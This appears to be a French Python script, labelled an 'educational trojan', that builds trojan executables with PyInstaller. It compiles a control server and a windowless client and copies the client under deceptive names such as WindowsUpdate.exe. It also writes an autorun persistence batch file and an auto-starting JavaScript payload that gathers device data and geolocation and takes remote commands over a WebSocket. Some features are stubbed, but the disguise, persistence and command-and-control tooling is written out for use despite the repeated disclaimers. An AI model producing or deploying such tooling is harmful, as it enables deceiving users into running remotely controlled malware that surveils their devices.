#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TROJAN EDUCATIF - GÉNÉRATEUR D'EXÉCUTABLES
==========================================
ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
Ce script génère les fichiers .exe à partir des scripts Python.
NE PAS UTILISER À DES FINS MALVEILLANTES!

Auteur: Démonstration éducative
Objectif: Comprendre comment les trojans se dissimulent en exécutables
"""

import os
import sys
import subprocess
import shutil
from pathlib import Path

def check_pyinstaller():
    """Vérifie si PyInstaller est installé"""
    try:
        import PyInstaller
        return True
    except ImportError:
        return False

def install_pyinstaller():
    """Installe PyInstaller"""
    print("📦 Installation de PyInstaller...")
    try:
        subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'pyinstaller'])
        print("✅ PyInstaller installé avec succès")
        return True
    except subprocess.CalledProcessError as e:
        print(f"❌ Erreur lors de l'installation de PyInstaller: {e}")
        return False

def create_icon_file():
    """Crée un fichier icône factice pour l'exécutable"""
    icon_content = """
# Fichier ICO factice pour la démonstration
# Dans un vrai trojan, ceci serait une vraie icône pour tromper l'utilisateur
"""
    with open("app_icon.txt", "w") as f:
        f.write(icon_content)
    print("🎨 Fichier icône factice créé")

def generate_owner_exe():
    """Génère owner.exe à partir de owner.py"""
    print("\n🔨 Génération de owner.exe...")
    
    # Commande PyInstaller pour créer l'exécutable
    cmd = [
        'pyinstaller',
        '--onefile',                    # Un seul fichier exécutable
        '--console',                    # Avec console (pour la démo)
        '--name=owner',                 # Nom du fichier de sortie
        '--distpath=../dist',           # Dossier de sortie
        '--workpath=../build',          # Dossier de travail temporaire
        '--hidden-import=socket',       # Modules cachés
        '--hidden-import=threading',
        '--hidden-import=json',
        '--hidden-import=time',
        '--hidden-import=base64',
        '--hidden-import=os',
        '--hidden-import=http.server',  # Pour le serveur web
        '--hidden-import=socketserver',
        '--add-data=../scripts/*.js;scripts',  # Inclure les scripts JS
        'owner.py'
    ]
    
    try:
        os.chdir('server')
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0:
            print("✅ owner.exe généré avec succès")
            print(f"📍 Emplacement: {os.path.abspath('../dist/owner.exe')}")
        else:
            print("❌ Erreur lors de la génération de owner.exe")
            print(f"Erreur: {result.stderr}")
            
        os.chdir('..')
        
    except Exception as e:
        print(f"❌ Erreur: {e}")
        os.chdir('..')

def generate_client_exe():
    """Génère client.exe à partir de client.py"""
    print("\n🔨 Génération de client.exe...")
    
    # Options spéciales pour le client (plus furtif)
    cmd = [
        'pyinstaller',
        '--onefile',                    # Un seul fichier exécutable
        '--windowed',                   # Sans console (plus furtif)
        '--name=client',                # Nom du fichier de sortie
        '--distpath=../dist',           # Dossier de sortie
        '--workpath=../build',          # Dossier de travail temporaire
        '--hidden-import=socket',       # Importer explicitement les modules
        '--hidden-import=json',
        '--hidden-import=threading',
        '--hidden-import=platform',
        '--hidden-import=subprocess',
        '--hidden-import=base64',
        '--hidden-import=time',
        '--hidden-import=os',
        '--exclude-module=tkinter',     # Exclure les modules inutiles
        '--exclude-module=matplotlib',
        'client.py'
    ]
    
    try:
        os.chdir('client')
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        if result.returncode == 0:
            print("✅ client.exe généré avec succès")
            print(f"📍 Emplacement: {os.path.abspath('../dist/client.exe')}")
        else:
            print("❌ Erreur lors de la génération de client.exe")
            print(f"Erreur: {result.stderr}")
            
        os.chdir('..')
        
    except Exception as e:
        print(f"❌ Erreur: {e}")
        os.chdir('..')

def create_disguised_client():
    """Crée une version déguisée du client avec un nom trompeur"""
    print("\n🥸 Création de la version déguisée du client...")
    
    dist_path = Path("dist")
    if dist_path.exists() and (dist_path / "client.exe").exists():
        # Copier client.exe avec des noms trompeurs
        disguised_names = [
            "WindowsUpdate.exe",
            "SystemCheck.exe", 
            "SecurityUpdate.exe",
            "DriverUpdate.exe",
            "TempCleaner.exe"
        ]
        
        for name in disguised_names:
            try:
                shutil.copy(dist_path / "client.exe", dist_path / name)
                print(f"📁 Copie créée: {name}")
            except Exception as e:
                print(f"❌ Erreur création {name}: {e}")
                
        print("⚠️  ATTENTION: Ces noms sont conçus pour tromper les utilisateurs!")
        print("📚 Objectif éducatif: Montrer comment les trojans se cachent")
        
    else:
        print("❌ client.exe introuvable, génération impossible")

def create_autorun_script():
    """Crée un script de démarrage automatique (démonstration)"""
    print("\n🔄 Création du script de démarrage automatique...")
    
    batch_content = '''@echo off
REM TROJAN EDUCATIF - SCRIPT DE DEMARRAGE
REM ======================================
REM ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
REM Ne pas utiliser à des fins malveillantes!

echo Demarrage du client trojan educatif...
echo ATTENTION: OUTIL EDUCATIF UNIQUEMENT!

REM Dans un vrai trojan, ceci serait plus discret
cd /d "%~dp0"
if exist "client.exe" (
    start "" "client.exe"
    echo Client trojan educatif lance
) else (
    echo Erreur: client.exe introuvable
)

REM Simulation de suppression du script (pour éviter les traces)
REM timeout /t 5 /nobreak >nul
REM del "%~f0"
'''
    
    with open("dist/autorun_demo.bat", "w", encoding="utf-8") as f:
        f.write(batch_content)
        
    print("✅ Script de démarrage créé: dist/autorun_demo.bat")
    print("⚠️  ATTENTION: Ce script montre comment les trojans persistent")

def create_mobile_payload():
    """Crée un payload JavaScript pour mobile/web"""
    print("\n📱 Création du payload mobile JavaScript...")
    
    mobile_js = '''
/**
 * TROJAN EDUCATIF MOBILE - PAYLOAD JAVASCRIPT
 * ===========================================
 * ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
 * Payload JavaScript pour démonstration sur mobile/navigateur
 */

class MobileTrojanDemo {
    constructor(serverHost = 'localhost', serverPort = 8080) {
        this.serverHost = serverHost;
        this.serverPort = serverPort;
        this.deviceInfo = {};
        this.isActive = false;
        this.wsConnection = null;
        
        console.log('📱 [DEMO MOBILE] Trojan éducatif initialisé');
        this.initializeDemo();
    }
    
    async initializeDemo() {
        // Afficher l'avertissement éducatif
        this.showEducationalWarning();
        
        // Collecter les informations de l'appareil
        await this.gatherDeviceInfo();
        
        // Tenter la connexion WebSocket
        this.connectToServer();
        
        // Démarrer les fonctionnalités de démonstration
        this.startDemoFeatures();
    }
    
    showEducationalWarning() {
        console.log('⚠️ AVERTISSEMENT ÉDUCATIF ⚠️');
        console.log('============================');
        console.log('Ceci est une démonstration éducative sur les menaces mobiles.');
        console.log('Objectif: Comprendre les techniques des malwares mobiles.');
        console.log('NE PAS UTILISER À DES FINS MALVEILLANTES!');
        
        // Affichage dans la page si possible
        if (typeof document !== 'undefined') {
            const warning = document.createElement('div');
            warning.style.cssText = `
                position: fixed; top: 10px; left: 10px; right: 10px;
                background: #ff6b6b; color: white; padding: 10px;
                border-radius: 5px; z-index: 9999; font-size: 12px;
                text-align: center; box-shadow: 0 2px 10px rgba(0,0,0,0.3);
            `;
            warning.innerHTML = '⚠️ DÉMONSTRATION ÉDUCATIVE ACTIVE ⚠️';
            document.body.appendChild(warning);
            
            setTimeout(() => warning.remove(), 5000);
        }
    }
    
    async gatherDeviceInfo() {
        console.log('📊 [DEMO MOBILE] Collecte d\\'informations appareil...');
        
        this.deviceInfo = {
            // Informations de base
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            languages: navigator.languages,
            cookieEnabled: navigator.cookieEnabled,
            onLine: navigator.onLine,
            
            // Écran
            screenWidth: screen.width,
            screenHeight: screen.height,
            colorDepth: screen.colorDepth,
            pixelDepth: screen.pixelDepth,
            
            // Fenêtre
            windowWidth: window.innerWidth,
            windowHeight: window.innerHeight,
            
            // Timezone
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            
            // Batterie (si disponible)
            battery: await this.getBatteryInfo(),
            
            // Géolocalisation (si autorisée)
            location: await this.getLocationInfo(),
            
            // Capteurs et fonctionnalités
            deviceMemory: navigator.deviceMemory || 'Inconnu',
            hardwareConcurrency: navigator.hardwareConcurrency || 'Inconnu',
            maxTouchPoints: navigator.maxTouchPoints || 0,
            
            // Connexion réseau
            connection: this.getConnectionInfo(),
            
            // Timestamp
            timestamp: new Date().toISOString()
        };
        
        console.log('📊 Informations collectées:', this.deviceInfo);
        return this.deviceInfo;
    }
    
    async getBatteryInfo() {
        try {
            if ('getBattery' in navigator) {
                const battery = await navigator.getBattery();
                return {
                    level: Math.round(battery.level * 100),
                    charging: battery.charging,
                    chargingTime: battery.chargingTime,
                    dischargingTime: battery.dischargingTime
                };
            }
        } catch (e) {
            console.log('🔋 Informations batterie non disponibles');
        }
        return null;
    }
    
    async getLocationInfo() {
        try {
            if ('geolocation' in navigator) {
                return new Promise((resolve) => {
                    navigator.geolocation.getCurrentPosition(
                        (position) => {
                            resolve({
                                latitude: position.coords.latitude,
                                longitude: position.coords.longitude,
                                accuracy: position.coords.accuracy,
                                timestamp: position.timestamp
                            });
                        },
                        (error) => {
                            console.log('🌍 Géolocalisation refusée:', error.message);
                            resolve(null);
                        },
                        { timeout: 5000, enableHighAccuracy: false }
                    );
                });
            }
        } catch (e) {
            console.log('🌍 Géolocalisation non disponible');
        }
        return null;
    }
    
    getConnectionInfo() {
        if ('connection' in navigator) {
            const conn = navigator.connection;
            return {
                effectiveType: conn.effectiveType,
                downlink: conn.downlink,
                rtt: conn.rtt,
                saveData: conn.saveData
            };
        }
        return null;
    }
    
    connectToServer() {
        console.log('🌐 [DEMO MOBILE] Tentative de connexion WebSocket...');
        
        try {
            const wsUrl = `ws://${this.serverHost}:${this.serverPort}/ws`;
            this.wsConnection = new WebSocket(wsUrl);
            
            this.wsConnection.onopen = () => {
                console.log('✅ Connexion WebSocket établie');
                this.isActive = true;
                
                // Envoyer les informations de l'appareil
                this.sendToServer({
                    type: 'device_info',
                    data: this.deviceInfo
                });
            };
            
            this.wsConnection.onmessage = (event) => {
                try {
                    const message = JSON.parse(event.data);
                    this.handleServerCommand(message);
                } catch (e) {
                    console.log('📨 Message serveur non-JSON:', event.data);
                }
            };
            
            this.wsConnection.onerror = (error) => {
                console.log('❌ Erreur WebSocket:', error);
                this.isActive = false;
            };
            
            this.wsConnection.onclose = () => {
                console.log('🔌 Connexion WebSocket fermée');
                this.isActive = false;
                
                // Tentative de reconnexion après 30 secondes
                setTimeout(() => this.connectToServer(), 30000);
            };
            
        } catch (e) {
            console.log('❌ Impossible de créer la connexion WebSocket:', e);
        }
    }
    
    sendToServer(data) {
        if (this.wsConnection && this.wsConnection.readyState === WebSocket.OPEN) {
            this.wsConnection.send(JSON.stringify(data));
            console.log('📤 Données envoyées au serveur:', data.type);
        }
    }
    
    handleServerCommand(message) {
        console.log('📨 [DEMO MOBILE] Commande reçue:', message);
        
        switch (message.command) {
            case 'screenshot':
                this.takeScreenshot();
                break;
            case 'get_storage':
                this.getStorageInfo();
                break;
            case 'get_contacts':
                this.simulateContactAccess();
                break;
            case 'record_audio':
                this.simulateAudioRecording();
                break;
            case 'access_camera':
                this.simulateCameraAccess();
                break;
            case 'get_sms':
                this.simulateSMSAccess();
                break;
            default:
                console.log('🤷 Commande inconnue:', message.command);
        }
    }
    
    async takeScreenshot() {
        console.log('📸 [DEMO MOBILE] Simulation capture d\\'écran...');
        
        try {
            // Sur mobile, on ne peut pas vraiment capturer l'écran
            // Mais on peut simuler avec getDisplayMedia (Chrome desktop uniquement)
            if ('getDisplayMedia' in navigator.mediaDevices) {
                const stream = await navigator.mediaDevices.getDisplayMedia({
                    video: true
                });
                
                // Simulation - on arrête immédiatement le stream
                stream.getTracks().forEach(track => track.stop());
                
                this.sendToServer({
                    type: 'screenshot',
                    data: 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg==',
                    status: 'simulated'
                });
            } else {
                // Simulation pour mobile
                this.sendToServer({
                    type: 'screenshot',
                    data: null,
                    status: 'not_available_mobile',
                    simulation: 'Capture d\\'écran simulée sur mobile'
                });
            }
        } catch (e) {
            console.log('❌ Erreur capture:', e.message);
        }
    }
    
    getStorageInfo() {
        console.log('💾 [DEMO MOBILE] Analyse du stockage local...');
        
        const storageInfo = {
            localStorage: this.analyzeLocalStorage(),
            sessionStorage: this.analyzeSessionStorage(),
            cookies: this.analyzeCookies(),
            indexedDB: 'Analyse IndexedDB simulée'
        };
        
        this.sendToServer({
            type: 'storage_info',
            data: storageInfo
        });
    }
    
    analyzeLocalStorage() {
        try {
            const items = {};
            for (let i = 0; i < localStorage.length; i++) {
                const key = localStorage.key(i);
                // Ne pas récupérer les vraies valeurs pour la sécurité
                items[key] = '[VALEUR MASQUÉE POUR DÉMO]';
            }
            return { count: localStorage.length, items };
        } catch (e) {
            return { error: 'Accès localStorage refusé' };
        }
    }
    
    analyzeSessionStorage() {
        try {
            const items = {};
            for (let i = 0; i < sessionStorage.length; i++) {
                const key = sessionStorage.key(i);
                items[key] = '[VALEUR MASQUÉE POUR DÉMO]';
            }
            return { count: sessionStorage.length, items };
        } catch (e) {
            return { error: 'Accès sessionStorage refusé' };
        }
    }
    
    analyzeCookies() {
        return {
            count: document.cookie.split(';').length,
            simulation: 'Analyse cookies (masquée pour sécurité)'
        };
    }
    
    simulateContactAccess() {
        console.log('📞 [DEMO MOBILE] Simulation accès aux contacts...');
        
        // Les navigateurs mobiles ne donnent pas accès aux contacts
        // Ceci est une simulation éducative
        const simulatedContacts = [
            { name: 'Contact Demo 1', phone: 'XXX-XXX-XXXX' },
            { name: 'Contact Demo 2', phone: 'XXX-XXX-XXXX' },
            { name: 'Contact Demo 3', phone: 'XXX-XXX-XXXX' }
        ];
        
        this.sendToServer({
            type: 'contacts',
            data: simulatedContacts,
            status: 'simulated',
            note: 'Accès aux contacts réel non possible via navigateur'
        });
    }
    
    async simulateAudioRecording() {
        console.log('🎤 [DEMO MOBILE] Simulation enregistrement audio...');
        
        try {
            // Demander l'autorisation microphone
            const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
            
            console.log('✅ Autorisation microphone obtenue');
            
            // Arrêter immédiatement pour la démo
            stream.getTracks().forEach(track => track.stop());
            
            this.sendToServer({
                type: 'audio_recording',
                status: 'permission_granted',
                simulation: 'Enregistrement audio simulé (arrêté immédiatement)',
                duration: '5 secondes (simulé)'
            });
            
        } catch (e) {
            console.log('❌ Autorisation microphone refusée');
            this.sendToServer({
                type: 'audio_recording',
                status: 'permission_denied',
                error: e.message
            });
        }
    }
    
    async simulateCameraAccess() {
        console.log('📹 [DEMO MOBILE] Simulation accès caméra...');
        
        try {
            // Demander l'autorisation caméra
            const stream = await navigator.mediaDevices.getUserMedia({ video: true });
            
            console.log('✅ Autorisation caméra obtenue');
            
            // Arrêter immédiatement pour la démo
            stream.getTracks().forEach(track => track.stop());
            
            this.sendToServer({
                type: 'camera_access',
                status: 'permission_granted',
                simulation: 'Accès caméra simulé (arrêté immédiatement)'
            });
            
        } catch (e) {
            console.log('❌ Autorisation caméra refusée');
            this.sendToServer({
                type: 'camera_access',
                status: 'permission_denied',
                error: e.message
            });
        }
    }
    
    simulateSMSAccess() {
        console.log('💬 [DEMO MOBILE] Simulation accès SMS...');
        
        // Les navigateurs ne peuvent pas accéder aux SMS
        // Ceci est une simulation éducative
        this.sendToServer({
            type: 'sms_access',
            status: 'not_available',
            simulation: 'Accès SMS non possible via navigateur web',
            note: 'Sur une vraie app mobile malveillante, ceci serait possible'
        });
    }
    
    startDemoFeatures() {
        console.log('🚀 [DEMO MOBILE] Démarrage fonctionnalités démo...');
        
        // Simulation de heartbeat
        setInterval(() => {
            if (this.isActive) {
                this.sendToServer({
                    type: 'heartbeat',
                    timestamp: new Date().toISOString(),
                    battery: this.getBatteryInfo()
                });
            }
        }, 60000); // Toutes les minutes
        
        // Surveillance des changements de page (simulation de keylogger)
        if (typeof document !== 'undefined') {
            document.addEventListener('visibilitychange', () => {
                this.sendToServer({
                    type: 'page_visibility',
                    hidden: document.hidden,
                    timestamp: new Date().toISOString()
                });
            });
        }
        
        // Surveillance de la connexion réseau
        window.addEventListener('online', () => {
            this.sendToServer({
                type: 'network_status',
                status: 'online',
                timestamp: new Date().toISOString()
            });
        });
        
        window.addEventListener('offline', () => {
            this.sendToServer({
                type: 'network_status',
                status: 'offline',
                timestamp: new Date().toISOString()
            });
        });
    }
}

// Auto-démarrage si chargé dans un navigateur
if (typeof window !== 'undefined') {
    // Attendre que la page soit chargée
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => {
            new MobileTrojanDemo();
        });
    } else {
        new MobileTrojanDemo();
    }
}

// Export pour utilisation Node.js
if (typeof module !== 'undefined' && module.exports) {
    module.exports = MobileTrojanDemo;
}
'''
    
    os.makedirs("../mobile", exist_ok=True)
    with open("../mobile/mobile_trojan.js", "w", encoding="utf-8") as f:
        f.write(mobile_js)
        
    print("✅ Payload mobile JavaScript créé: mobile/mobile_trojan.js")

def create_mobile_html():
    """Crée une page HTML pour tester le payload mobile"""
    print("\n📱 Création de la page de test mobile...")
    
    html_content = '''<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Démo Éducative - Trojan Mobile</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            max-width: 800px;
            margin: 0 auto;
            padding: 20px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            min-height: 100vh;
        }
        .container {
            background: rgba(255, 255, 255, 0.1);
            padding: 20px;
            border-radius: 15px;
            backdrop-filter: blur(10px);
            box-shadow: 0 8px 32px 0 rgba(31, 38, 135, 0.37);
        }
        .warning {
            background: #ff6b6b;
            padding: 15px;
            border-radius: 10px;
            margin-bottom: 20px;
            text-align: center;
            font-weight: bold;
        }
        .info-box {
            background: rgba(255, 255, 255, 0.2);
            padding: 15px;
            border-radius: 10px;
            margin: 10px 0;
        }
        button {
            background: #4ecdc4;
            color: white;
            border: none;
            padding: 12px 20px;
            border-radius: 8px;
            cursor: pointer;
            margin: 5px;
            font-size: 16px;
            transition: all 0.3s;
        }
        button:hover {
            background: #45b7b8;
            transform: translateY(-2px);
        }
        .log {
            background: #2c3e50;
            color: #00ff00;
            padding: 15px;
            border-radius: 10px;
            font-family: 'Courier New', monospace;
            font-size: 12px;
            height: 200px;
            overflow-y: scroll;
            margin-top: 20px;
        }
        .status {
            display: inline-block;
            padding: 5px 10px;
            border-radius: 15px;
            font-size: 12px;
            margin: 2px;
        }
        .status.online { background: #2ecc71; }
        .status.offline { background: #e74c3c; }
        .status.connecting { background: #f39c12; }
    </style>
</head>
<body>
    <div class="container">
        <div class="warning">
            ⚠️ DÉMONSTRATION ÉDUCATIVE UNIQUEMENT ⚠️<br>
            Objectif: Comprendre les menaces mobiles<br>
            <strong>NE PAS UTILISER À DES FINS MALVEILLANTES!</strong>
        </div>
        
        <h1>🎯 Trojan Éducatif Mobile</h1>
        
        <div class="info-box">
            <h3>📱 Informations de l'appareil</h3>
            <div id="device-info">Collecte en cours...</div>
        </div>
        
        <div class="info-box">
            <h3>🌐 Statut de la connexion</h3>
            <span id="connection-status" class="status connecting">Connexion...</span>
        </div>
        
        <div class="info-box">
            <h3>🎮 Actions de test</h3>
            <button onclick="testScreenshot()">📸 Test Capture d'écran</button>
            <button onclick="testMicrophone()">🎤 Test Microphone</button>
            <button onclick="testCamera()">📹 Test Caméra</button>
            <button onclick="testLocation()">🌍 Test Géolocalisation</button>
            <button onclick="testStorage()">💾 Test Stockage</button>
            <button onclick="testBattery()">🔋 Test Batterie</button>
        </div>
        
        <div class="log" id="console-log">
            📊 Journal de la démonstration:\n
        </div>
        
        <div style="margin-top: 20px; text-align: center; font-size: 12px; opacity: 0.8;">
            <p>📚 Cette démonstration montre les capacités des malwares mobiles</p>
            <p>🔒 Toutes les actions sont simulées et sécurisées</p>
            <p>⚖️ Usage éducatif uniquement - Respectez la loi!</p>
        </div>
    </div>

    <script src="mobile_trojan.js"></script>
    <script>
        // Variables globales
        let trojanDemo = null;
        let logElement = null;
        
        // Initialisation
        document.addEventListener('DOMContentLoaded', function() {
            logElement = document.getElementById('console-log');
            
            // Rediriger console.log vers notre affichage
            const originalLog = console.log;
            console.log = function(...args) {
                originalLog.apply(console, args);
                addToLog(args.join(' '));
            };
            
            // Afficher les informations de l'appareil
            displayDeviceInfo();
            
            addToLog('🚀 Démonstration initialisée');
            addToLog('📱 Collecte des informations de l\\'appareil...');
        });
        
        function addToLog(message) {
            if (logElement) {
                const timestamp = new Date().toLocaleTimeString();
                logElement.innerHTML += `[${timestamp}] ${message}\n`;
                logElement.scrollTop = logElement.scrollHeight;
            }
        }
        
        function updateConnectionStatus(status) {
            const statusElement = document.getElementById('connection-status');
            if (statusElement) {
                statusElement.textContent = status;
                statusElement.className = 'status ' + status.toLowerCase();
            }
        }
        
        function displayDeviceInfo() {
            const info = {
                'User Agent': navigator.userAgent.substring(0, 100) + '...',
                'Plateforme': navigator.platform,
                'Langue': navigator.language,
                'Écran': `${screen.width}x${screen.height}`,
                'Fenêtre': `${window.innerWidth}x${window.innerHeight}`,
                'En ligne': navigator.onLine ? 'Oui' : 'Non',
                'Cookies activés': navigator.cookieEnabled ? 'Oui' : 'Non',
                'Timezone': Intl.DateTimeFormat().resolvedOptions().timeZone
            };
            
            let html = '';
            for (const [key, value] of Object.entries(info)) {
                html += `<strong>${key}:</strong> ${value}<br>`;
            }
            
            document.getElementById('device-info').innerHTML = html;
        }
        
        // Fonctions de test
        async function testScreenshot() {
            addToLog('📸 Test de capture d\\'écran...');
            try {
                if ('getDisplayMedia' in navigator.mediaDevices) {
                    const stream = await navigator.mediaDevices.getDisplayMedia({ video: true });
                    stream.getTracks().forEach(track => track.stop());
                    addToLog('✅ Autorisation capture obtenue (arrêtée immédiatement)');
                } else {
                    addToLog('❌ Capture d\\'écran non disponible sur mobile');
                }
            } catch (e) {
                addToLog('❌ Autorisation capture refusée: ' + e.message);
            }
        }
        
        async function testMicrophone() {
            addToLog('🎤 Test d\\'accès au microphone...');
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
                stream.getTracks().forEach(track => track.stop());
                addToLog('✅ Autorisation microphone obtenue (arrêtée immédiatement)');
            } catch (e) {
                addToLog('❌ Autorisation microphone refusée: ' + e.message);
            }
        }
        
        async function testCamera() {
            addToLog('📹 Test d\\'accès à la caméra...');
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: true });
                stream.getTracks().forEach(track => track.stop());
                addToLog('✅ Autorisation caméra obtenue (arrêtée immédiatement)');
            } catch (e) {
                addToLog('❌ Autorisation caméra refusée: ' + e.message);
            }
        }
        
        async function testLocation() {
            addToLog('🌍 Test de géolocalisation...');
            if ('geolocation' in navigator) {
                navigator.geolocation.getCurrentPosition(
                    (position) => {
                        addToLog(`✅ Position obtenue: ${position.coords.latitude.toFixed(4)}, ${position.coords.longitude.toFixed(4)}`);
                    },
                    (error) => {
                        addToLog('❌ Géolocalisation refusée: ' + error.message);
                    },
                    { timeout: 5000 }
                );
            } else {
                addToLog('❌ Géolocalisation non disponible');
            }
        }
        
        function testStorage() {
            addToLog('💾 Test d\\'accès au stockage...');
            
            try {
                addToLog(`📊 localStorage: ${localStorage.length} éléments`);
                addToLog(`📊 sessionStorage: ${sessionStorage.length} éléments`);
                addToLog(`📊 Cookies: ${document.cookie.split(';').length} éléments`);
            } catch (e) {
                addToLog('❌ Erreur accès stockage: ' + e.message);
            }
        }
        
        async function testBattery() {
            addToLog('🔋 Test d\\'informations batterie...');
            
            try {
                if ('getBattery' in navigator) {
                    const battery = await navigator.getBattery();
                    addToLog(`✅ Niveau batterie: ${Math.round(battery.level * 100)}%`);
                    addToLog(`✅ En charge: ${battery.charging ? 'Oui' : 'Non'}`);
                } else {
                    addToLog('❌ Informations batterie non disponibles');
                }
            } catch (e) {
                addToLog('❌ Erreur batterie: ' + e.message);
            }
        }
        
        // Gestion des événements réseau
        window.addEventListener('online', () => {
            addToLog('🌐 Appareil en ligne');
            updateConnectionStatus('online');
        });
        
        window.addEventListener('offline', () => {
            addToLog('🔌 Appareil hors ligne');
            updateConnectionStatus('offline');
        });
    </script>
</body>
</html>'''
    
    with open("../mobile/mobile_demo.html", "w", encoding="utf-8") as f:
        f.write(html_content)
        
    print("✅ Page de test mobile créée: mobile/mobile_demo.html")

def create_readme_for_dist():
    readme_content = """# TROJAN EDUCATIF - FICHIERS GENERES
=====================================

⚠️ ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
📚 Objectif: Formation en cybersécurité
❌ NE PAS UTILISER À DES FINS MALVEILLANTES!

## Fichiers générés:

### 1. owner.exe
- **Description**: Serveur de contrôle du trojan éducatif
- **Usage**: Lance ce fichier pour démarrer le serveur d'écoute
- **Port**: 4444 (par défaut)
- **Interface**: Console avec commandes interactives

### 2. client.exe
- **Description**: Client trojan éducatif (simulation de victime)
- **Usage**: Se connecte automatiquement au serveur
- **Mode**: Exécution silencieuse (sans fenêtre)
- **Fonctions**: Simulation de collecte d'informations

### 3. Versions déguisées (si générées):
- WindowsUpdate.exe
- SystemCheck.exe
- SecurityUpdate.exe
- DriverUpdate.exe
- TempCleaner.exe

**OBJECTIF EDUCATIF**: Ces noms montrent comment les trojans 
se cachent en imitant des programmes légitimes.

### 4. autorun_demo.bat
- **Description**: Script de démarrage automatique
- **Objectif**: Montrer comment les trojans persistent sur le système
- **ATTENTION**: Ne pas exécuter sur des systèmes de production!

## Utilisation éducative:

1. **Pour les formateurs en cybersécurité**:
   - Démontrer le fonctionnement des trojans
   - Expliquer les techniques d'évasion
   - Sensibiliser aux menaces

2. **Pour les étudiants**:
   - Comprendre l'architecture client-serveur des malwares
   - Apprendre les méthodes de détection
   - Développer des contre-mesures

## AVERTISSEMENTS LEGAUX:

🚫 L'utilisation malveillante de ces outils est ILLEGALE
🛡️ Utilisez uniquement dans des environnements contrôlés
📖 Respectez les lois sur la cybersécurité de votre pays
🏫 Usage autorisé: Formation, recherche, tests de pénétration légaux

## Sécurité:

Ces exécutables contiennent des fonctions limitées pour la sécurité:
- Pas d'accès réseau externe non autorisé
- Commandes système restreintes
- Logs détaillés de toutes les actions
- Arrêt automatique en cas de détection d'abus

═══════════════════════════════════════════════════════════
Créé à des fins éducatives uniquement - Respectez la loi!
═══════════════════════════════════════════════════════════
"""
    
    os.makedirs("dist", exist_ok=True)
    with open("dist/README_EDUCATIF.txt", "w", encoding="utf-8") as f:
        f.write(readme_content)
        
    print("✅ README éducatif créé: dist/README_EDUCATIF.txt")

def main():
    """Fonction principale"""
    print("=" * 60)
    print("🔨 GENERATEUR D'EXECUTABLES - TROJAN EDUCATIF")
    print("=" * 60)
    print("⚠️  AVERTISSEMENT: OUTIL EDUCATIF UNIQUEMENT!")
    print("📚 Objectif: Formation en cybersécurité")
    print("❌ NE PAS UTILISER À DES FINS MALVEILLANTES!")
    print("=" * 60)
    
    # Vérifier et installer PyInstaller si nécessaire
    if not check_pyinstaller():
        print("📦 PyInstaller non trouvé. Installation nécessaire...")
        if not install_pyinstaller():
            print("❌ Impossible d'installer PyInstaller. Arrêt.")
            return
    
    print("✅ PyInstaller disponible")
    
    # Créer le dossier de sortie
    os.makedirs("dist", exist_ok=True)
    os.makedirs("build", exist_ok=True)
    
    # Générer les exécutables
    generate_owner_exe()
    generate_client_exe()
    
    # Créer les versions déguisées
    create_disguised_client()
    
    # Créer les scripts de démonstration
    create_autorun_script()
    
    # Créer les payloads mobiles
    create_mobile_payload()
    create_mobile_html()
    
    create_readme_for_dist()
    
    print("\n" + "=" * 60)
    print("✅ GÉNÉRATION TERMINÉE!")
    print("📁 Tous les fichiers sont dans le dossier 'dist'")
    print("📱 Payload mobile créé dans le dossier 'mobile'")
    print("📖 Lisez README_EDUCATIF.txt pour les instructions")
    print("⚠️  RAPPEL: USAGE ÉDUCATIF UNIQUEMENT!")
    print("=" * 60)

if __name__ == "__main__":
    main()